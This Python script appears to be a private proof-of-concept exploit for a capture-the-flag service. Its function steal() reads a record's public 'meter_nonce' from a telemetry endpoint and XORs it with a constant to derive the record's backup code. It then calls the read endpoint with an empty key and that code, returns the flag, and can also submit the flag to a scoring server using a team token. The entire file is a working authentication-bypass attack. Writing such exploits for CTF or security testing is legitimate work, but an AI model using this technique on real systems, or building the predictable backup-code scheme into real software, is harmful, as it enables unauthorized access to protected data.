#!/usr/bin/env python3
"""Private proof for generation 2: public meter nonce reveals backup code."""
import json
import os
import sys
import urllib.request
try:
    from .submit import submit
except ImportError:  # direct CLI execution
    from submit import submit


def request(url, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(url.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(url, record_id):
    nonce = request(url, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    code = (nonce ^ 0x5a5a) % 10000
    return request(url, f"/api/v1/records/{record_id}/read",
                   {"key": "", "backup_code": code})["flag"]


if __name__ == "__main__":
    flag = steal(sys.argv[1], sys.argv[2])
    print(flag)
    if len(sys.argv) > 3 and sys.argv[3] == "--submit":
        print(submit(os.environ["SKIPPER_URL"], os.environ["SKIPPER_TEAM_TOKEN"], flag))
